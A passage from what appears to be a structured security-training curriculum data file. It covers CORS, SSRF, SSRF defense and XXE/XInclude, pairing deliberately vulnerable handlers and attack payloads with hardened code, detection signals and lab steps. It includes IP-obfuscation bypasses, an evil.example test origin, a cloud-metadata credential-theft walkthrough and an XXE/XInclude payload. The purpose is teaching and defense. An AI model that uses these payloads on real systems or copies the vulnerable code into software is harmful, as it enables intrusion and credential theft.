          "Setting Access-Control-Max-Age: 86400 causes browsers to cache preflight approvals for 24 hours even after a compromised partner origin is removed server-side.",
        mitigation:
          "Keep Access-Control-Max-Age modest (e.g., 600 seconds) and always enforce server-side authentication and authorization.",
        example:
          "Setting `Access-Control-Max-Age` to 24 hours lets browsers keep using a revoked partner origin until expiry; keep it short such as `600` seconds.",
      },
    ],
    detection: [
      {
        source: "API gateway / reverse proxy access logs",
        signal:
          "Requests sending `Origin: null` or untrusted origins to credentialed endpoints paired with reflected `Access-Control-Allow-Origin` response headers.",
        example:
          "Gateway logs alert when credentialed API responses reflect `Origin: null` or an unlisted external origin in `Access-Control-Allow-Origin`.",
      },
      {
        source: "DAST / header policy scanners",
        signal:
          "Scheduled scans alerting if any authenticated route reflects arbitrary origins, trusts `null` with credentials, or omits `Vary: Origin`.",
        example:
          "Automated header checks flag authenticated endpoints returning arbitrary reflected origins or missing `Vary: Origin`.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "Static checks flagging permissive CORS configs (`origin: true` with `credentials: true` or unanchored regex origin matchers).",
        example:
          "SAST rules fail builds that configure `origin: true` alongside `credentials: true` or use unanchored regexes for CORS matching.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local Express API on `localhost:3000` alongside PortSwigger CORS labs (origin reflection, `Origin: null`, trusted insecure subdomain), then audit headers with `curl` and Burp Suite.",
      tools: ["Burp Suite", "curl", "Corsy / CORScanner", "Chrome DevTools"],
      verificationSteps: [
        "Send `curl -H 'Origin: https://untrusted.example' -I http://localhost:3000/api/me` and verify `Access-Control-Allow-Origin` is omitted.",
        "Send `curl -H 'Origin: null' -I http://localhost:3000/api/me` and verify neither `ACAO` nor `ACAC` is returned.",
        "Test a lookalike origin (`https://app.example.internal.evil.example`) to confirm exact `Set` matching blocks prefix/suffix bypasses.",
        "Verify `Vary: Origin` is present alongside existing `Vary` tokens on allowed-origin responses so caches segment keys properly.",
      ],
    },
    relatedIds: [9, 10, 21, 29],
  },
  {
    id: 13,
    slug: "13-ssrf-blind-oast",
    stageId: 1,
    title: "Server-Side Request Forgery (SSRF) & Blind OAST SSRF",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Make a backend server, webhook runner, or headless renderer send requests on your behalf. Aim them at internal admin panels, localhost services, or cloud metadata endpoints.",
    mentalModel:
      "Backend servers sit inside trusted private networks. Examples are private cloud networks (VPCs), the loopback interface, and link-local metadata endpoints. Outside attackers cannot reach these directly. When an application accepts an attacker's URL, webhook, or resource link and fetches it server-side with no strict destination controls, the attacker turns the server into an internal network proxy.",
    instantExamples: {
      small:
        "Fetching an unvalidated user URL server-side exposes internal services or cloud metadata; enforcing an exact `https:` host allowlist and `redirect: \"error\"` blocks it.",
      tricky:
        "Blocking literal loopback strings with a regex fails against alternate IP notations, IPv4-mapped IPv6 addresses, or an external HTTP `302` redirect to an internal address.",
    },
    standards: [
      "OWASP Top 10:2025 A01 (Broken Access Control - absorbed SSRF)",
      "OWASP API Security Top 10:2023 API7 (SSRF)",
      "CWE-918 (Server-Side Request Forgery)",
      "MITRE ATT&CK T1190 / T1552",
    ],
    subtopics: [
      {
        title: "Direct Response SSRF & Cloud Metadata Theft",
        explanation:
          "When fetched responses are returned (image proxies, URL previews, link unfurlers), attackers target 169.254.169.254 (AWS IMDSv1, GCP/Azure metadata with or without header injection) or internal admin ports (127.0.0.1:8080).",
        keyMechanism:
          "Supply internal IPs or metadata URLs in import/preview parameters to read IAM role credentials or internal service responses.",
        example:
          "Fetching arbitrary URLs server-side exposes internal HTTP admin ports and `169.254.169.254` metadata unless destinations match an exact `https:` allowlist.",
      },
      {
        title: "IP Obfuscation & Parser Differential Bypasses",
        explanation:
          "Naive string denylists blocking '127.0.0.1' or 'localhost' fail against decimal (2130706433), octal (0177.0.0.1), hex (0x7f000001), IPv6 loopback ([::1]), IPv4-mapped IPv6 ([::ffff:127.0.0.1]), and URL authority confusion (http://allowed.com@127.0.0.1/).",
        keyMechanism:
          "Exploit differences between the URL validator parser and the HTTP client library's host resolution.",
        example:
          "Regex string filters miss alternate IP encodings and URL authority mismatches; parse once with the standard `URL` API and validate the resolved binary IP.",
      },
      {
        title: "Blind Out-of-Band (OAST) SSRF",
        explanation:
          "Webhooks, PDF renderers, or async media processors rarely return the fetched response body; attackers supply an OAST Collaborator/Interactsh domain to observe DNS/HTTP callbacks, HTTP client User-Agents, and internal timings.",
        keyMechanism:
          "Measure internal port states via response timing differentials or confirm outbound SSRF via external DNS/HTTP interaction logs.",
        example:
          "Async webhook or PDF workers that suppress response bodies still reveal internal reachability via timing and outbound requests; isolate them behind an egress proxy (`Smokescreen`).",
      },
      {
        title: "Redirect Chaining & Protocol Smuggling",
        explanation:
          "If an HTTP client follows 301/302 redirects automatically, an attacker passes an allowlisted domain that responds with Location: http://169.254.169.254/..., or abuses non-HTTP schemes (file://, gopher://) in legacy clients like curl or libcurl.",
        keyMechanism:
          "Chain an Open Redirect or attacker-controlled 302 redirect to bounce past ingress domain validation.",
        example:
          "An allowlisted URL returning an HTTP `302` redirect to a private IP bypasses pre-request checks unless redirects are disabled (`redirect: \"error\"`) or re-validated per hop.",
      },
    ],
    practicalExample: {
      title: "Exploiting a Webhook / Avatar Fetcher with Alternate IP Encoding and Redirects",
      scenario:
        "An image-import endpoint blocks literal '127.0.0.1' and '169.254.169.254' strings via regex, then fetches the URL using node-fetch with default redirects enabled.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "avatar-fetch.vulnerable.ts",
        code: `import type { Request, Response } from "express";

export async function importAvatar(req: Request, res: Response) {
  const url = String(req.body.avatarUrl ?? "");
  // Flawed string check: bypassed by alternative IP formats, IPv4-mapped IPv6, or 302 redirects
  if (/127\\.0\\.0\\.1|localhost|169\\.254\\.169\\.254/i.test(url)) {
    return res.status(400).json({ error: "Blocked host" });
  }
  const upstream = await fetch(url); // Follows 3xx redirects automatically and returns raw body
  const body = await upstream.text();
  return res.status(200).send(body);
}`,
        annotation:
          "String regexes miss alternative IP representations and fail when `fetch()` automatically follows an external HTTP 302 redirect to an internal address.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "avatar-fetch.safe.ts",
        code: `import type { Request, Response } from "express";

const ALLOWED_AVATAR_HOSTS = new Set(["avatars.example.com", "cdn.example.com"]);

export async function importAvatar(req: Request, res: Response) {
  let parsed: URL;
  try {
    parsed = new URL(String(req.body.avatarUrl ?? ""));
  } catch {
    return res.status(400).json({ error: "Invalid URL" });
  }
  if (parsed.protocol !== "https:" || parsed.port || parsed.username || !ALLOWED_AVATAR_HOSTS.has(parsed.hostname)) {
    return res.status(400).json({ error: "Host or scheme not permitted" });
  }
  const upstream = await fetch(parsed.toString(), {
    redirect: "error",
    signal: AbortSignal.timeout(4000),
  });
  const contentType = upstream.headers.get("content-type") ?? "";
  if (!upstream.ok || !contentType.startsWith("image/")) {
    return res.status(502).json({ error: "Invalid upstream image response" });
  }
  return res.status(200).json({ imported: true, contentType });
}`,
        annotation:
          "Enforces `https:`, rejects userinfo/non-default ports, restricts destinations to an exact CDN hostname `Set`, disables redirects (`redirect: \"error\"`), bounds timeouts, and verifies an `image/` response (for arbitrary user URLs, pair with socket-pinned IP validation in #14).",
      },
      walkthrough: [
        "Locate URL, webhook, XML, PDF export, or SVG upload inputs that trigger outbound server requests.",
        "Point the input at an Interactsh or Burp Collaborator URL to confirm blind outbound connectivity and identify the HTTP client.",
        "Test alternative IP encodings (IPv6-mapped ::ffff:, decimal, 0.0.0.0), URL authority confusion (expected.com@127.0.0.1), and 302 redirects.",
        "Where AWS IMDSv1 is suspected, request /latest/meta-data/iam/security-credentials/; on newer hosts, test local ECS (169.254.170.2) or internal unauthenticated HTTP admin services.",
      ],
    },
    caveats: [
      {
        title: "IMDSv2 stops GET-only SSRF, not custom-header or local RCE SSRF",
        detail:
          "AWS IMDSv2 requires a PUT request with X-aws-ec2-metadata-token-ttl-seconds, blocking simple GET SSRF. However, SSRF primitives that permit custom HTTP methods/headers (such as gopher://, CRLF injection, or headless browser JS fetch) or ECS task metadata (169.254.170.2) still require strict network-layer and application-layer defense.",
        example:
          "Enforcing `IMDSv2` blocks plain `GET` metadata theft, yet headless browsers and custom-header fetchers still need `VPC` egress and host allowlist controls.",
      },
      {
        title: "HTML-to-PDF and headless Chromium converters are prime blind SSRF engines",
        detail:
          "Rendering user HTML with Puppeteer, Playwright, or wkhtmltopdf fetches <iframe src='http://169.254.169.254/...'> or <script src=...> inside the server's VPC with full JavaScript capability.",
        example:
          "VPC-hosted `Puppeteer` or `wkhtmltopdf` renderers fetch embedded subresources inside private networks unless outbound access is isolated.",
      },
      {
        title: "0.0.0.0 routes to localhost on Linux/macOS",
        detail:
          "Blocking 127.0.0.0/8 alone overlooks 0.0.0.0/8 (especially http://0.0.0.0:8080/), which connects directly to loopback listeners on Linux.",
        example:
          "A denylist blocking only `127.0.0.0/8` misses the unspecified `0.0.0.0/8` range, which routes to loopback listeners on Linux.",
      },
    ],
    edgeCases: [
      {
        title: "URL Parser Differential Between Validator and HTTP Client",
        scenario:
          "A validator parses http://allowed.tld\\@127.0.0.1/ as host 'allowed.tld', whereas the downstream HTTP library normalizes the backslash or authority and connects to 127.0.0.1.",
        mitigation:
          "Use the exact same WHATWG URL parser for validation and request execution, reject embedded userinfo (username/password), and validate at the resolved socket IP.",
        example:
          "Divergence between a regex check and the HTTP client parser splits host authority; parse once with `new URL()`, reject `username`, and check the resolved IP.",
      },
      {
        title: "Blind SSRF via Link-Preview or Webhook Retries",
        scenario:
          "An endpoint responds 'Webhook saved' immediately, then probes the target 3 times from a background worker, letting attackers scan internal ports via timing or error telemetry.",
        mitigation:
          "Apply full SSRF defenses inside the asynchronous worker right at TCP connection time, not only on the synchronous API route.",
        example:
          "Validating a webhook URL only on `POST /webhooks` misses async retries unless the background worker runs the same socket-pinned guard.",
      },
      {
        title: "DNS Rebinding After Initial Validation",
        scenario:
          "A domain resolves to a public IP during validation, then resolves to 127.0.0.1 milliseconds later when the HTTP library opens the socket.",
        mitigation:
          "Resolve once, validate the IP, and pin that exact IP into the socket dialer (Technique #14).",
        example:
          "Validating DNS separately before calling `fetch()` allows a `TTL=0` hostname to switch from a public IP to a private IP on the second lookup.",
      },
    ],
    detection: [
      {
        source: "Cloud / VPC egress flow logs",
        signal:
          "Outbound traffic from web-tier workloads targeting link-local metadata ranges (`169.254.169.254`), loopback, or unauthorized internal RFC1918 ports.",
        example:
          "VPC flow telemetry alerts on web-tier connections targeting `169.254.169.254` or unauthorized `RFC1918` internal ports.",
      },
      {
        source: "Egress proxy / DNS resolver logs",
        signal:
          "User-triggered outbound lookups resolving external hostnames to private/reserved IPs or contacting newly observed external callback domains.",
        example:
          "Egress proxy telemetry flags external hostnames resolving to private `CIDR` space or contacting newly observed callback domains.",
      },
      {
        source: "Application & cloud metadata telemetry",
        signal:
          "Spikes in blocked redirect errors, outbound fetch timeouts, or IMDSv1 tokenless request metrics on compute instances.",
        example:
          "Cloud telemetry alerts on `IMDSv1` tokenless metadata hits or spikes in `redirect: \"error\"` and outbound fetch timeouts.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local Express avatar-import service alongside a Docker mock metadata container on `localhost` and PortSwigger SSRF labs to test denylist bypasses and verify allowlist hardening.",
      tools: ["Burp Suite + Collaborator", "Interactsh", "Nuclei", "curl"],
      verificationSteps: [
        "Confirm a local callback listener on `localhost` receives an outbound request from the unhardened webhook parameter and record its `User-Agent`.",
        "Test alternative IP encodings (IPv4-mapped IPv6, decimal) and a local 302 redirect against the denylist before patching.",
        "Verify the hardened handler rejects non-allowlisted hosts, non-HTTPS schemes, and 302 redirect responses with HTTP 400/502.",
        "Inspect local egress proxy or application logs to confirm blocked private-IP and redirect attempts generate telemetry.",
      ],
    },
    relatedIds: [14, 15, 74, 82],
  },
  {
    id: 14,
    slug: "14-ssrf-defense-allowlisting",
    stageId: 1,
    title: "SSRF Defense (Resolve-Then-Validate & Egress Allowlisting)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Stop Server-Side Request Forgery (SSRF) and DNS rebinding. Enforce domain allowlists, resolve and pin public IP addresses at socket connect time, block private IPv4 ranges (CIDR), and turn off automatic redirects.",
    mentalModel:
      "Checking a URL string, or doing a DNS lookup before calling `fetch()`, opens a Time-of-Check to Time-of-Use (TOCTOU) race. A malicious DNS server with TTL=0 can answer with a public IP during the check and an internal IP when the HTTP client connects. Solid SSRF defense checks the destination inside the network dialer itself. It pins the checked public IP onto the socket, blocks redirects, and enforces private cloud (VPC) egress firewalls.",
    instantExamples: {
      small:
        "Resolving DNS once, verifying every IP is public unicast via `ipaddr.js`, and pinning that IP inside the `https.request` `lookup` hook stops both internal access and DNS rebinding.",
      tricky:
        "Validating only `records[0]` breaks on dual-stack hosts when a second `AAAA` record resolves to loopback; every returned A and AAAA record must pass public-unicast checks.",
    },
    standards: [
      "OWASP ASVS 5.0 V1.3 / V13 (SSRF & Egress Configuration)",
      "OWASP Top 10:2025 A01 (Broken Access Control)",
      "OWASP SSRF Prevention Cheat Sheet",
      "CWE-918 / CWE-367 (TOCTOU Race Condition)",
    ],
    subtopics: [
      {
        title: "Resolve-Then-Validate & Socket IP Pinning",
        explanation:
          "Custom DNS lookup hooks inside the HTTP agent resolve the target hostname once, validate every returned IP against private/reserved CIDR ranges, and pass the verified IP directly to the TCP connect socket.",
        keyMechanism:
          "Eliminate the second DNS resolution entirely so TTL=0 DNS rebinding cannot swap the target IP between check and connect.",
        example:
          "Returning the pre-validated IP directly from the Node `https.request` `lookup` callback removes the second DNS query that enables `TTL=0` rebinding.",
      },
      {
        title: "Comprehensive IPv4 & IPv6 Reserved Range Blocking",
        explanation:
          "Denylists must cover loopback (127.0.0.0/8, ::1), RFC1918 (10/8, 172.16/12, 192.168/16), link-local/IMDS (169.254/16, fe80::/10, fd00:ec2::254), CGNAT (100.64/10), unspecified (0.0.0.0/8, ::), IPv6 ULA (fc00::/7), and IPv4-mapped IPv6 (::ffff:0:0/96).",
        keyMechanism:
          "Unwrap IPv4-mapped IPv6 addresses to IPv4 before checking CIDR tables so ::ffff:127.0.0.1 is never misclassified as public.",
        example:
          "Unwrapping IPv4-mapped IPv6 addresses via `toIPv4Address()` before checking `addr.range() === \"unicast\"` blocks loopback, RFC1918, CGNAT, and link-local ranges together.",
      },
      {
        title: "Disabling Redirects & Restricting Schemes/Ports",
        explanation:
          "Only allow https: (or http: if strictly needed) on standard ports 443/80, reject URL userinfo (@), and set redirect: 'manual' so 301/302 responses either fail or re-enter the full validator.",
        keyMechanism:
          "Never allow the HTTP client to auto-follow redirects silently.",
        example:
          "Enforcing `https:` on port `443`, rejecting embedded credentials, and rejecting HTTP `3xx` responses closes protocol smuggling and redirect bounces.",
      },
      {
        title: "Egress Proxy Isolation & VPC Defense-in-Depth",
        explanation:
          "Route untrusted outbound user fetches (webhooks, link previews) through a dedicated egress proxy (e.g., Smokescreen / Envoy) sitting outside private VPC subnets with zero access to internal services or metadata IPs.",
        keyMechanism:
          "Enforce network-level default-deny egress firewall rules so even a parser zero-day in Chromium/FFmpeg cannot reach RFC1918 space.",
        example:
          "Routing webhook traffic through a dedicated egress proxy (`Smokescreen` / `Envoy`) with default-deny `VPC` rules stops native binaries from reaching private subnets.",
      },
    ],
    practicalExample: {
      title: "Socket-Pinned SSRF Guard Defeating DNS Rebinding and IPv4-Mapped IPv6",
      scenario:
        "Implementing a Node.js/TypeScript webhook dispatcher that pins the validated IP inside the HTTP/HTTPS lookup hook and refuses redirects.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "ssrf-toctou.vulnerable.ts",
        code: `import dns from "node:dns/promises";
import ipaddr from "ipaddr.js";

export async function unsafeFetchUrl(targetUrl: string) {
  const u = new URL(targetUrl);
  const { address } = await dns.lookup(u.hostname);
  if (ipaddr.parse(address).range() !== "unicast") {
    throw new Error("Blocked private IP");
  }
  // TOCTOU Bug: fetch() performs its OWN fresh DNS lookup milliseconds later!
  // A TTL=0 DNS rebinding server returns 93.184.216.34 above, then 169.254.169.254 below.
  return fetch(targetUrl);
}`,
        annotation:
          "Calling dns.lookup() separately before fetch() leaves a TOCTOU window where a second DNS query resolves to an internal IP, and fetch() still follows 302 redirects.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "ssrf-pinned.safe.ts",
        code: `import dns from "node:dns/promises";
import https from "node:https";
import ipaddr from "ipaddr.js";

const MAX_BYTES = 1_048_576;

function isPublicUnicast(rawIp: string): boolean {
  let addr = ipaddr.parse(rawIp);
  if (addr.kind() === "ipv6" && (addr as ipaddr.IPv6).isIPv4MappedAddress()) {
    addr = (addr as ipaddr.IPv6).toIPv4Address();
  }
  return addr.range() === "unicast";
}

export async function safeHttpsGet(rawUrl: string): Promise<string> {
  const parsed = new URL(rawUrl);
  if (parsed.protocol !== "https:" || parsed.username || parsed.password) {
    throw new Error("Only clean HTTPS URLs permitted");
  }
  if (parsed.port && parsed.port !== "443") {
    throw new Error("Only port 443 permitted");
  }
  const records = await dns.lookup(parsed.hostname, { all: true, verbatim: true });
  const safeRecord = records.find((r) => isPublicUnicast(r.address));
  if (!safeRecord || records.some((r) => !isPublicUnicast(r.address))) {
    throw new Error("Blocked non-public or mixed DNS resolution");
  }

  return new Promise((resolve, reject) => {
    const req = https.request(
      {
        hostname: parsed.hostname,
        port: 443,
        path: parsed.pathname + parsed.search,
        method: "GET",
        autoSelectFamily: false,
        // Pin exact validated IP (handling both single and all:true lookup contracts in Node 20+)
        lookup: (_host, opts, cb) => {
          if (opts && typeof opts === "object" && opts.all) {
            cb(null, [{ address: safeRecord.address, family: safeRecord.family }]);
          } else {
            cb(null, safeRecord.address, safeRecord.family);
          }
        },
        servername: parsed.hostname,
        timeout: 4000,
      },
      (res) => {
        if (res.statusCode && res.statusCode >= 300 && res.statusCode < 400) {
          res.resume();
          return reject(new Error("Redirects are disabled"));
        }
        const chunks: Buffer[] = [];
        let total = 0;
        res.on("data", (chunk: Buffer) => {
          total += chunk.length;
          if (total > MAX_BYTES) {
            req.destroy(new Error("Response exceeds size limit"));
            return;
          }
          chunks.push(chunk);
        });
        res.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
      },
    );
    req.on("timeout", () => req.destroy(new Error("Request timed out")));
    req.on("error", reject);
    req.end();
  });
}`,
        annotation:
          "Enforces port 443, validates every A/AAAA record (unwrapping IPv4-mapped IPv6), pins the verified IP in the Node 20+-compatible lookup hook with TLS SNI preserved, disables redirects, aborts on timeout, and caps response bytes.",
      },
      walkthrough: [
        "Parse the URL using the WHATWG URL parser, enforcing https:, allowed ports, and empty username/password.",
        "If the business domain permits it, enforce an exact domain allowlist before any DNS query runs.",
        "Query all A and AAAA records once, unwrap IPv4-mapped IPv6 addresses, and reject if any returned IP falls outside public unicast space.",
        "Pin the verified IP inside the socket dialer callback (preserving TLS SNI), disable redirects, and route outbound traffic through an isolated egress proxy.",
      ],
    },
    caveats: [
      {
        title: "Happy Eyeballs / dual-stack fallback can bypass single-address checks",
        detail:
          "If a domain returns both a valid public IPv4 A record and a malicious IPv6 ::1 AAAA record, validating only records[0] lets the HTTP stack fall back to ::1. Always require ALL returned records to be public.",
        example:
          "Checking only the first DNS answer lets a dual-stack client fall back to a second private `AAAA` record unless `records.every()` passes validation.",
      },
      {
        title: "Redirect re-validation must re-run the full pipeline",
        detail:
          "If redirects must be supported, cap hop count (e.g., max 2) and send every Location URL back through scheme, allowlist, and socket-pinned IP validation.",
        example:
          "Allowing even one unvalidated `Location` redirect reopens internal targeting; if hops are required, cap them and re-run scheme, host, and IP pinning checks.",
      },
      {
        title: "Application-layer checks cannot protect external subprocesses like Chromium or curl",
        detail:
          "Headless browsers and media tools resolve DNS natively in C/C++; pair them with an HTTP egress proxy (e.g., Smokescreen) and VPC security groups blocking 169.254.0.0/16 and RFC1918.",
        example:
          "Native binaries like `Chromium` or `curl` bypass Node/Python lookup hooks, requiring an egress proxy plus `VPC` blocks on `169.254.0.0/16` and `RFC1918`.",
      },
    ],
    edgeCases: [
      {
        title: "DNS Rebinding TOCTOU (TTL=0 Alternating Public/Private IPs)",
        scenario:
          "An attacker operates a custom authoritative DNS server (e.g., 1u.ms or rbndr.us) returning 1.2.3.4 on query #1 and 169.254.169.254 on query #2.",
        mitigation:
          "Pin the validated IP directly inside the TCP socket dialer (or custom lookup hook) so the OS resolver is never invoked a second time.",
        example:
          "A `TTL=0` authoritative zone that alternates public and private answers defeats separate pre-flight `dns.lookup()` calls unless the validated IP is pinned to the socket.",
      },
      {
        title: "Cloud-Specific Non-RFC1918 Metadata Endpoints",
        scenario:
          "A standard RFC1918 check allows AWS IPv6 metadata (fd00:ec2::254), Alibaba metadata (100.100.100.200, inside CGNAT 100.64.0.0/10), or GCP metadata.google.internal.",
        mitigation:
          "Use a comprehensive library like ipaddr.js checking range() === 'unicast' (which excludes CGNAT, ULA fc00::/7, link-local, and loopback) and require IMDSv2 + VPC isolation.",
        example:
          "Blocking only RFC1918 ranges misses CGNAT and IPv6 cloud metadata endpoints, whereas requiring `ipaddr.parse(ip).range() === \"unicast\"` excludes all reserved blocks.",
      },
      {
        title: "TLS SNI Mismatch When Connecting to a Pinned IP",
        scenario:
          "Connecting directly to https://93.184.216.34 fails certificate verification because the server presents a certificate for example.com, not the IP.",
        mitigation:
          "Keep hostname in URL/Host header and pass servername: parsed.hostname to TLS options while overriding only the socket's lookup callback.",
        example:
          "Passing `servername: parsed.hostname` alongside a custom `lookup` callback preserves TLS certificate verification while still connecting to the pinned IP.",
      },
    ],
    detection: [
      {
        source: "Application SSRF guard logs",
        signal:
          "Denied outbound fetch events capturing target hostname, resolved non-public IP, and rejection reason (reserved CIDR, mixed DNS, redirect, or disallowed port).",
        example:
          "SSRF guard telemetry records blocked outbound attempts with `hostname`, non-public `ip` range, and rejection reason.",
      },
      {
        source: "Egress proxy / VPC flow logs",
        signal:
          "Alerts on any direct outbound TCP connection from application subnets bypassing the dedicated egress proxy or targeting link-local/RFC1918 ranges.",
        example:
          "VPC flow telemetry alerts on direct outbound `TCP` connections from app subnets bypassing the dedicated egress proxy.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "Static rules flagging raw `fetch()`, `axios`, or `http.request()` calls receiving untrusted URLs instead of the shared socket-pinned HTTP client.",
        example:
          "Static analysis fails builds when untrusted URLs flow into raw `fetch()` or `axios` instead of the hardened pinned client.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local DNS responder (e.g., CoreDNS or Python `dnslib` on `localhost`) that alternates public and private IPs with TTL=0, and verify socket pinning defeats TOCTOU rebinding.",
      tools: ["Node.js / Python", "CoreDNS / dnslib (Docker)", "iptables / AWS IMDSv2", "Smokescreen"],
      verificationSteps: [
        "Point a local TTL=0 DNS mock alternating between a public IP and `127.0.0.1` at the hardened fetcher and confirm zero private connections occur.",
        "Test `https://[::ffff:169.254.169.254]/` and mixed A/AAAA responses to verify `ipaddr.js` unwrapping blocks them before socket creation.",
        "Confirm HTTP 302 redirects to internal URLs terminate immediately without following.",
        "Verify non-443 ports (e.g., `:8080`) and responses exceeding `MAX_BYTES` are rejected cleanly.",
      ],
    },
    relatedIds: [13, 51, 73, 74],
  },
  {
    id: 15,
    slug: "15-xxe-xinclude-injection",
    stageId: 1,
    title: "XML External Entity (XXE) & XInclude Injection",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Exploit XML parsers that still allow DTDs or external entities to read local server files or perform Server-Side Request Forgery (SSRF). Harden parsers by disabling DTDs completely.",
    mentalModel:
      "XML documents can declare Document Type Definitions (DTDs). A DTD can define reusable entities, including SYSTEM entities that point to local files (`file:///etc/passwd`) or to internal HTTP endpoints. When an application feeds untrusted XML into a parser that has DTD processing or XInclude enabled by default, the parser fetches and expands those external resources during parsing, before application logic ever looks at the DOM.",
    instantExamples: {
      small:
        "Enabling `disallow-doctype-decl` and `setXIncludeAware(false)` on `DocumentBuilderFactory` stops XML parsers from resolving local files or internal URLs during parsing.",
      tricky:
        "An application with no XML API routes can still suffer XXE when server-side document or image libraries parse uploaded `.docx`, `.xlsx`, or `.svg` files with DTDs enabled.",
    },
    standards: [
      "OWASP Top 10:2025 A02 / A05",
      "OWASP ASVS 5.0 V1.5 (Safe XML Parsing & Deserialization)",
      "CWE-611 (Improper Restriction of XML External Entity Reference)",
      "CWE-776 (Improper Restriction of Recursive Entity References - Billion Laughs)",
    ],
    subtopics: [
      {
        title: "Classic In-Band External Entity File & SSRF Disclosure",
        explanation:
          "Declaring <!ENTITY xxe SYSTEM 'file:///etc/hostname'> inside a DOCTYPE and referencing &xxe; inside an echoed XML element dumps local files or internal HTTP responses directly into the application reply.",
        keyMechanism:
          "Define a general entity pointing to file:// or http:// and place &xxe; inside a reflected node.",
        example:
          "When external general entities are enabled, a DTD entity reference expands local files or internal responses into the DOM; disallowing `DOCTYPE` blocks it outright.",
      },
      {
        title: "Blind OAST & Error-Based Parameter Entities",
        explanation:
          "When parsed XML values are never echoed back, attackers use DTD parameter entities (%xxe;) inside an externally hosted DTD to concatenate local files into an outbound HTTP URL query string or force a verbose parser error containing the file.",
        keyMechanism:
          "Host an external DTD defining nested parameter entities that exfiltrate file contents via HTTP or local system DTD error triggers.",
        example:
          "Setting `external-parameter-entities` and `load-external-dtd` to `false` prevents blind outbound callbacks and parser-error leaks when XML values are not echoed.",
      },
      {
        title: "XInclude Injection Without DOCTYPE Control",
        explanation:
          "When user input is embedded inside an existing server-side XML document (such as a SOAP request) rather than owning the root document, attackers cannot inject DOCTYPE; instead they inject <xi:include xmlns:xi='http://www.w3.org/2001/XInclude' parse='text' href='file:///etc/passwd'/>.",
        keyMechanism:
          "Abuse XML Inclusions (XInclude) inside nested elements whenever the parser leaves setXIncludeAware(true).",
        example:
          "Setting `setXIncludeAware(false)` ensures nested `<xi:include>` elements inside server-assembled XML documents cannot fetch local or network resources.",
      },
      {
        title: "Cross-Stack XML Parser Hardening",
        explanation:
          "Default parser settings vary dangerously across languages (Java DocumentBuilderFactory, PHP <8.0, older libxml2 flags). Secure defense sets disallow-doctype-decl=true, disables external general/parameter entities, and disables XInclude.",
        keyMechanism:
          "Prefer JSON over XML where possible; otherwise use defusedxml (Python) or explicitly lock down DTDs and external schemas.",
        example:
          "Using `defusedxml` in Python or configuring `FEATURE_SECURE_PROCESSING` with `disallow-doctype-decl` in Java standardizes safe XML defaults across services.",
      },
    ],
    practicalExample: {
      title: "Hardening Java XML Parsing Against XXE, Billion Laughs, and XInclude",
      scenario:
        "An enterprise invoicing service parses uploaded XML/SOAP payloads using Java DocumentBuilderFactory.",
      vulnerableOrAttack: {
        language: "xml",
        filename: "xxe-and-xinclude-attack.xml",
        code: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE invoice [
  <!ENTITY sample SYSTEM "file:///var/app/lab-canary.txt">
]>
<invoice>
  <vendor>&sample;</vendor>
  <!-- If DOCTYPE is stripped, XInclude inside a SOAP/XML body still resolves when XIncludeAware is true -->
  <notes xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="http://metadata.example.internal/health"/>
  </notes>
</invoice>`,
        annotation:
          "Default Java `DocumentBuilderFactory` resolves external `SYSTEM` entities from the local filesystem and, when `XIncludeAware` is enabled, evaluates `<xi:include>` even without a `DOCTYPE`.",
      },
      hardenedOrDefense: {
        language: "c",
        filename: "SafeXmlParser.java",
        code: `// Java XML parser hardening (CWE-611 / OWASP XML Security Cheat Sheet)
public static Document parseSafe(InputStream xmlStream) throws Exception {
  DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
  dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
  dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
  dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
  dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
  dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
  dbf.setXIncludeAware(false);
  dbf.setExpandEntityReferences(false);
  dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
  dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
  return dbf.newDocumentBuilder().parse(xmlStream);
}`,
        annotation:
          "Combining `FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`, disabled XInclude, and empty `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` blocks external entities, Billion Laughs DoS, and nested fragment inclusions.",
      },
      walkthrough: [
        "Identify every XML ingestion surface: API XML bodies, SOAP endpoints, SAML assertions, RSS importers, SVG image processors, and XLSX/DOCX uploads.",
        "Test classic <!DOCTYPE ... SYSTEM 'http://<oast-id>/'> first, then test parameter entities (%dtd;) and <xi:include> inside XML nodes.",
        "Verify parser configuration across all factories (DocumentBuilderFactory, SAXParserFactory, XMLInputFactory, TransformerFactory).",
        "Confirm remediation by submitting both an XXE payload and a Billion Laughs recursive entity payload and asserting immediate parser rejection.",
      ],
    },
    caveats: [
      {
        title: "Disabling external entities alone leaves Billion Laughs DoS intact",
        detail:
          "If internal DTDs remain enabled, a 1KB XML payload defining nested internal entities expands into gigabytes of RAM during parsing; always set disallow-doctype-decl to true.",
        example:
          "Leaving internal DTDs enabled permits exponential entity expansion that exhausts parser memory unless `disallow-doctype-decl` is set to `true`.",
      },
      {
        title: "XML lives inside non-.xml file uploads",
        detail:
          "Office documents (.docx, .xlsx, .pptx) are ZIP archives containing XML files, and .svg images are XML documents; server-side parsers processing uploads routinely trigger XXE.",
        example:
          "Uploaded `.xlsx` spreadsheets and `.svg` avatars contain XML parsed by backend libraries that must also disable DTDs and external entity resolution.",
      },
      {
